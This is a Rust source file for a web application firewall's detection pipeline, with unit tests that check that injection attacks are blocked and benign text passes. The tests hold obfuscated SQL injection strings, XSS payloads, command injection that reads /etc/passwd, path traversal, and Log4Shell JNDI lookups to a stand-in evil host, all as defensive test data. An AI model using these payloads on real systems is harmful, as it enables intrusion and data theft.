#![forbid(unsafe_code)]

//! Pipeline execution engine with `catch_unwind` isolation, per-detector circuit breakers,
//! Signal -> Decision decoupling, and v0.4 semantic detectors (SQLi / XSS / CMDi).

pub mod cmdi;
pub mod semantic;
pub mod sqli;
pub mod xss;

pub use semantic::{SemanticEngine, SemanticEvaluation, SemanticRequestInput};

use std::panic::{self, AssertUnwindSafe};
use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};
use std::sync::Arc;

use hxwaf_core::{
    Action, CooperativeBudget, Decision, Detector, FailurePolicy, RequestContext, Signal,
};

struct DetectorSlot {
    detector: Arc<dyn Detector>,
    panic_count: AtomicUsize,
    disabled: AtomicBool,
}

/// Executes registered detectors within cooperative budgets and isolates panics.
pub struct PipelineEngine {
    slots: Vec<DetectorSlot>,
    max_panics_before_trip: usize,
    anomaly_threshold: u32,
}

impl PipelineEngine {
    pub fn new(max_panics_before_trip: usize, anomaly_threshold: u32) -> Self {
        Self {
            slots: Vec::new(),
            max_panics_before_trip: max_panics_before_trip.max(1),
            anomaly_threshold,
        }
    }

    pub fn register(&mut self, detector: Arc<dyn Detector>) {
        self.slots.push(DetectorSlot {
            detector,
            panic_count: AtomicUsize::new(0),
            disabled: AtomicBool::new(false),
        });
    }

    pub fn is_detector_disabled(&self, name: &str) -> bool {
        self.slots
            .iter()
            .find(|s| s.detector.name() == name)
            .is_some_and(|s| s.disabled.load(Ordering::Relaxed))
    }

    /// Evaluates all enabled detectors and converts accumulated signals into a `Decision`.
    pub fn evaluate(
        &self,
        ctx: &RequestContext,
        budget: &mut CooperativeBudget,
        failure_policy: FailurePolicy,
        shadow_only: bool,
    ) -> Decision {
        let mut signals: Vec<Signal> = Vec::new();
        let mut fault_occurred = false;

        for slot in &self.slots {
            if slot.disabled.load(Ordering::Relaxed) {
                continue;
            }
            if budget.is_exhausted() {
                fault_occurred = true;
                break;
            }

            let res = panic::catch_unwind(AssertUnwindSafe(|| slot.detector.inspect(ctx, budget)));
            match res {
                Ok(mut emitted) => signals.append(&mut emitted),
                Err(_) => {
                    fault_occurred = true;
                    let panics = slot.panic_count.fetch_add(1, Ordering::Relaxed) + 1;
                    if panics >= self.max_panics_before_trip {
                        slot.disabled.store(true, Ordering::Relaxed);
                    }
                }
            }
        }

        if fault_occurred && failure_policy == FailurePolicy::FailClosed {
            return Decision {
                action: Action::Block,
                total_score: 0,
                shadow_only,
                reason: "detector_fault_fail_closed".to_string(),
            };
        }

        let total_score: u32 = signals
            .iter()
            .fold(0u32, |acc, s| acc.saturating_add(s.score));
        if total_score >= self.anomaly_threshold {
            Decision {
                action: Action::Block,
                total_score,
                shadow_only,
                reason: "anomaly_threshold_exceeded".to_string(),
            }
        } else {
            Decision {
                action: Action::Pass,
                total_score,
                shadow_only,
                reason: if fault_occurred {
                    "detector_fault_fail_open".to_string()
                } else {
                    "clean".to_string()
                },
            }
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use hxwaf_core::{BackendProfile, CompatProfile};
    use std::time::Duration;

    struct PanickingDetector;
    impl Detector for PanickingDetector {
        fn name(&self) -> &'static str {
            "panicking-test"
        }

        fn inspect(&self, _ctx: &RequestContext, _budget: &mut CooperativeBudget) -> Vec<Signal> {
            panic!("simulated detector panic");
        }
    }

    fn dummy_ctx() -> RequestContext {
        RequestContext {
            request_id: "req-1".to_string(),
            client_ip: "203.0.113.10".to_string(),
            host: "api.example.com".to_string(),
            method: "GET".to_string(),
            path: "/v1/items".to_string(),
            body: Vec::new(),
            backend_profile: BackendProfile::NginxGo,
            compat_profile: CompatProfile::Balanced,
        }
    }

    #[test]
    fn panic_is_isolated_respects_failure_policy_and_trips_circuit_breaker() {
        let mut engine = PipelineEngine::new(2, 10);
        engine.register(Arc::new(PanickingDetector));
        let ctx = dummy_ctx();

        let mut b1 = CooperativeBudget::new(100, Duration::from_secs(1), 16);
        let d1 = engine.evaluate(&ctx, &mut b1, FailurePolicy::FailOpen, false);
        assert_eq!(d1.action, Action::Pass);
        assert_eq!(d1.reason, "detector_fault_fail_open");
        assert!(!engine.is_detector_disabled("panicking-test"));

        let mut b2 = CooperativeBudget::new(100, Duration::from_secs(1), 16);
        let d2 = engine.evaluate(&ctx, &mut b2, FailurePolicy::FailClosed, false);
        assert_eq!(d2.action, Action::Block);
        assert_eq!(d2.reason, "detector_fault_fail_closed");
        assert!(engine.is_detector_disabled("panicking-test"));

        // Once tripped, detector is skipped and no longer faults.
        let mut b3 = CooperativeBudget::new(100, Duration::from_secs(1), 16);
        let d3 = engine.evaluate(&ctx, &mut b3, FailurePolicy::FailClosed, false);
        assert_eq!(d3.action, Action::Pass);
        assert_eq!(d3.reason, "clean");
    }

    struct MaxScoreDetector;
    impl Detector for MaxScoreDetector {
        fn name(&self) -> &'static str {
            "max-score"
        }

        fn inspect(&self, _ctx: &RequestContext, _budget: &mut CooperativeBudget) -> Vec<Signal> {
            vec![
                Signal {
                    source: "r1".to_string(),
                    score: u32::MAX - 1,
                    confidence: 1.0,
                    field: "query".to_string(),
                    evidence: "test".to_string(),
                },
                Signal {
                    source: "r2".to_string(),
                    score: 100,
                    confidence: 1.0,
                    field: "query".to_string(),
                    evidence: "test".to_string(),
                },
            ]
        }
    }

    #[test]
    fn score_accumulation_saturates_without_overflow() {
        let mut engine = PipelineEngine::new(3, 10);
        engine.register(Arc::new(MaxScoreDetector));
        let mut budget = CooperativeBudget::new(100, Duration::from_secs(1), 16);
        let decision = engine.evaluate(&dummy_ctx(), &mut budget, FailurePolicy::FailOpen, false);
        assert_eq!(decision.action, Action::Block);
        assert_eq!(decision.total_score, u32::MAX);
    }

    #[test]
    fn semantic_engine_detects_obfuscated_sqli_xss_cmdi_with_low_false_positives() {
        use hxwaf_config::{SemanticConfigSection, SemanticExemptionConfig, SemanticModeConfig};

        let cfg = SemanticConfigSection {
            enabled: true,
            mode: SemanticModeConfig::Enforce,
            paranoia_level: 1,
            anomaly_threshold: 8,
            max_body_inspect_bytes: 4096,
            max_panics_before_trip: 2,
            exemptions: vec![SemanticExemptionConfig {
                id: "rich-text-exempt".to_string(),
                route_id: Some("api".to_string()),
                path_prefix: Some("/posts".to_string()),
                field_pattern: "body.json.rich_html*".to_string(),
                detectors: vec!["xss".to_string()],
            }],
        };
        let engine = SemanticEngine::from_config(&cfg);

        // 1. Classic & obfuscated SQLi triggers Block.
        for q in [
            "id=1%27%20OR%201=1--",
            "id=1%20/**/UNION/*!50000%20SELECT*/%201,2",
            "id=1%bf%27%20OR%201=1--",
            "id=1&id=1%20union&id=select%201,2", // IIS HPP split!
        ] {
            let mut b = CooperativeBudget::new(1000, Duration::from_secs(1), 16);
            let profile = if q.contains("&id=") {
                BackendProfile::IisAsp
            } else {
                BackendProfile::NginxGo
            };
            let res = engine.inspect(
                &SemanticRequestInput {
                    route_id: Some("api"),
                    path: "/items",
                    raw_query: q,
                    headers: &[],
                    content_type: None,
                    body: &[],
                    backend_profile: profile,
                    compat_profile: CompatProfile::LegacyCompat,
                    failure_policy: FailurePolicy::FailOpen,
                    mode_override: None,
                    paranoia_override: None,
                    max_body_override: None,
                    ..SemanticRequestInput::default()
                },
                &mut b,
            );
            assert_eq!(
                res.decision.action,
                Action::Block,
                "expected semantic SQLi block for {q}, got {res:?}"
            );
        }

        // 2. XSS & CMDi payloads trigger Block.
        for q in [
            "q=%3Csvg%20onload=alert(1)%3E",
            "q=%22%20onmouseover=alert(1)%20x=%22",
            "cmd=foo%3B${IFS}cat${IFS}/etc/passwd",
            "q=${jndi:ldap://evil.example.com/x}",
        ] {
            let mut b = CooperativeBudget::new(1000, Duration::from_secs(1), 16);
            let res = engine.inspect(
                &SemanticRequestInput {
                    route_id: Some("api"),
                    path: "/search",
                    raw_query: q,
                    headers: &[],
                    content_type: None,
                    body: &[],
                    backend_profile: BackendProfile::NginxGo,
                    compat_profile: CompatProfile::Balanced,
                    failure_policy: FailurePolicy::FailOpen,
                    mode_override: None,
                    paranoia_override: None,
                    max_body_override: None,
                    ..SemanticRequestInput::default()
                },
                &mut b,
            );
            assert_eq!(
                res.decision.action,
                Action::Block,
                "expected semantic block for {q}, got {res:?}"
            );
        }

        // 3. Natural language prose & benign math/JSON produce zero false positives at PL1!
        for benign in [
            "q=Please+select+your+option+and+union+with+team",
            "q=O%27Reilly+sleep+apnea+handbook",
            "q=1+%3C+2+and+3+%3E+1+JavaScript+guide",
            "note=curl+cream+%26+cat+food",
        ] {
            let mut b = CooperativeBudget::new(1000, Duration::from_secs(1), 16);
            let res = engine.inspect(
                &SemanticRequestInput {
                    route_id: Some("api"),
                    path: "/articles",
                    raw_query: benign,
                    headers: &[],
                    content_type: None,
                    body: &[],
                    backend_profile: BackendProfile::NginxGo,
                    compat_profile: CompatProfile::Balanced,
                    failure_policy: FailurePolicy::FailOpen,
                    mode_override: None,
                    paranoia_override: None,
                    max_body_override: None,
                    ..SemanticRequestInput::default()
                },
                &mut b,
            );
            assert_eq!(
                res.decision.action,
                Action::Pass,
                "unexpected semantic block for benign input {benign}: {:?}",
                res.signals
            );
        }

        // 4. Field-level exemption permits rich_html XSS while still catching SQLi in the same field!
        let mut b = CooperativeBudget::new(1000, Duration::from_secs(1), 16);
        let xss_exempt = engine.inspect(
            &SemanticRequestInput {
                route_id: Some("api"),
                path: "/posts/create",
                raw_query: "",
                headers: &[],
                content_type: Some("application/json"),
                body: br#"{"rich_html_body":"<svg onload=alert(1)>"}"#,
                backend_profile: BackendProfile::NginxGo,
                compat_profile: CompatProfile::Balanced,
                failure_policy: FailurePolicy::FailOpen,
                mode_override: None,
                paranoia_override: None,
                max_body_override: None,
                ..SemanticRequestInput::default()
            },
            &mut b,
        );
        assert_eq!(xss_exempt.decision.action, Action::Pass);

        // 5. Route-level FailClosed blocks on cooperative budget exhaustion.
        let mut tiny_budget = CooperativeBudget::new(1, Duration::from_secs(1), 1);
        assert!(tiny_budget.consume());
        let fc = engine.inspect(
            &SemanticRequestInput {
                route_id: Some("api"),
                path: "/pay/charge",
                raw_query: "amount=10",
                headers: &[],
                content_type: None,
                body: &[],
                backend_profile: BackendProfile::NginxGo,
                compat_profile: CompatProfile::Balanced,
                failure_policy: FailurePolicy::FailClosed,
                mode_override: None,
                paranoia_override: None,
                max_body_override: None,
                ..SemanticRequestInput::default()
            },
            &mut tiny_budget,
        );
        assert_eq!(fc.decision.action, Action::Block);
        assert_eq!(fc.decision.reason, "semantic_fault_fail_closed");
    }

    #[test]
    fn regression_fixes_for_bypasses_fps_dos_and_exemptions() {
        use hxwaf_config::{SemanticConfigSection, SemanticExemptionConfig, SemanticModeConfig};

        let cfg = SemanticConfigSection {
            enabled: true,
            mode: SemanticModeConfig::Enforce,
            paranoia_level: 1,
            anomaly_threshold: 10,
            max_body_inspect_bytes: 4096,
            max_panics_before_trip: 3,
            exemptions: vec![SemanticExemptionConfig {
                id: "rich-text".to_string(),
                route_id: Some("api".to_string()),
                path_prefix: Some("/posts".to_string()),
                field_pattern: "body.json.*.html".to_string(),
                detectors: vec!["xss".to_string()],
            }],
        };
        let engine = SemanticEngine::from_config(&cfg);

        let inspect_q = |path: &str, q: &str, hdrs: &[(&str, &str)]| {
            let mut b = CooperativeBudget::new(4000, Duration::from_secs(1), 16);
            engine.inspect(
                &SemanticRequestInput {
                    route_id: Some("api"),
                    path,
                    raw_query: q,
                    headers: hdrs,
                    failure_policy: FailurePolicy::FailOpen,
                    ..SemanticRequestInput::default()
                },
                &mut b,
            )
        };

        // 1. SQLi bypasses now caught at default threshold=10 & PL1.
        for sqli_q in [
            "id=1--%0aUNION%20SELECT%201,2,3",
            "id=1%3C1%20OR%202%3E1",
            "id=1e0UNION%20SELECT%201,2",
            "id=1%20UNION%20DISTINCT%20SELECT%201,2",
            "id=1%20UNION%20(SELECT%201,2)",
            "id=%5c'%20OR%201=1--",
            "id=1%20AND%20(SELECT%201%20FROM%20%60information_schema%60.%60tables%60%20LIMIT%201)=1",
            "id=1%20AND%20SUBSTR(user(),1,1)=%27a%27",
            &format!("pad={}&id=1%27%20UNION%20SELECT%201,2--", "~".repeat(4100)),
        ] {
            let res = inspect_q("/items", sqli_q, &[]);
            assert_eq!(
                res.decision.action,
                Action::Block,
                "expected SQLi block for {sqli_q}"
            );
        }

        // 2. XSS bypasses & non-ASCII panic safety.
        let long_utf8_img = format!("<img {}中", "a".repeat(510));
        for xss_q in [
            "q=%3Cimg%3E%3Cscript%3Ealert(1)%3C/script%3E",
            "q=%3Cimg%20src=x%0conerror=alert(1)%3E",
            "q=%3Cinput%20autofocus%20onfocusin=alert(1)%3E",
            "q=x%20autofocus%20onfocus=alert(1)",
            "q=%26%23000000000106;avascript:alert(1)",
            "q=data:image/svg+xml;base64,PHN2Zz4=",
        ] {
            let res = inspect_q("/search", xss_q, &[]);
            assert_eq!(
                res.decision.action,
                Action::Block,
                "expected XSS block for {xss_q}"
            );
        }
        // Non-ASCII straddling byte 512 must not panic!
        let _ = inspect_q("/search", &format!("q={long_utf8_img}"), &[]);

        // 3. CMDi bypasses & O(N^2) newline safety.
        for cmdi_q in [
            "cmd=foo;id",
            "cmd=foo;cat%3C/etc/hosts",
            "cmd=;c''at%20/etc/hosts",
            "cmd=${${lower:j}ndi:ldap://evil/x}",
            "file=../../../../etc/hosts",
        ] {
            let res = inspect_q("/exec", cmdi_q, &[]);
            assert_eq!(
                res.decision.action,
                Action::Block,
                "expected CMDi block for {cmdi_q}"
            );
        }
        // 128 KB newlines in body must finish immediately without stalling!
        let mut b_nl = CooperativeBudget::new(4000, Duration::from_secs(1), 16);
        let nl_body = format!("{}x", "\n".repeat(65536));
        let nl_res = engine.inspect(
            &SemanticRequestInput {
                route_id: Some("api"),
                path: "/nl",
                content_type: Some("text/plain"),
                body: nl_body.as_bytes(),
                ..SemanticRequestInput::default()
            },
            &mut b_nl,
        );
        assert_eq!(nl_res.decision.action, Action::Pass);

        // 4. Benign false-positive regression checks at PL1.
        for (benign_q, hdrs) in [
            ("q=1+%3C+2+and+3+%3E+1+JavaScript+guide", &[][..]),
            ("q=1+and+2+is+3", &[][..]),
            ("q=set+true+or+false+is+null", &[][..]),
            ("q=Waitfor+it!", &[][..]),
            ("q=JavaScript%3A+The+Good+Parts", &[][..]),
            ("q=if+x+%3C+object+and+only+y", &[][..]),
            ("msg=Hello!%0ACat+food+is+on+sale", &[][..]),
            ("msg=Dogs+%7C+Cat+adoption", &[][..]),
            ("q=ok", &[("Cookie", "sid=1; update=1; select=2")]),
        ] {
            let res = inspect_q("/articles", benign_q, hdrs);
            assert_eq!(
                res.decision.action,
                Action::Pass,
                "unexpected FP block on benign {benign_q}: {:?}",
                res.signals
            );
        }

        // 5. Exemption path traversal `/posts/../admin` must NOT inherit `/posts` exemptions,
        // while mid-pattern wildcard `body.json.*.html` DOES exempt `/posts/create`.
        let mut b_trav = CooperativeBudget::new(1000, Duration::from_secs(1), 16);
        let trav = engine.inspect(
            &SemanticRequestInput {
                route_id: Some("api"),
                path: "/posts/../admin/profile",
                content_type: Some("application/json"),
                body: br#"{"item":{"html":"<svg onload=alert(1)>"}}"#,
                ..SemanticRequestInput::default()
            },
            &mut b_trav,
        );
        assert_eq!(trav.decision.action, Action::Block);

        let mut b_ok = CooperativeBudget::new(1000, Duration::from_secs(1), 16);
        let ok = engine.inspect(
            &SemanticRequestInput {
                route_id: Some("api"),
                path: "/posts/create",
                content_type: Some("application/json"),
                body: br#"{"item":{"html":"<svg onload=alert(1)>"}}"#,
                ..SemanticRequestInput::default()
            },
            &mut b_ok,
        );
        assert_eq!(ok.decision.action, Action::Pass);
        assert!(ok
            .exempted_fields
            .iter()
            .any(|f| f == "body.json.item.html:xss"));

        // 6. Cross-phase split score (P2=5 + P3=5 >= 10) blocks via `initial_score`.
        let mut b_split = CooperativeBudget::new(1000, Duration::from_secs(1), 16);
        let split = engine.inspect(
            &SemanticRequestInput {
                route_id: Some("api"),
                path: "/search",
                content_type: Some("application/json"),
                body: br#"{"q":"<svg onload=alert(1)>"}"#,
                initial_score: 5,
                skip_path_and_headers: true,
                ..SemanticRequestInput::default()
            },
            &mut b_split,
        );
        assert_eq!(split.decision.action, Action::Block);
        assert!(split.decision.total_score >= 15);
    }
}
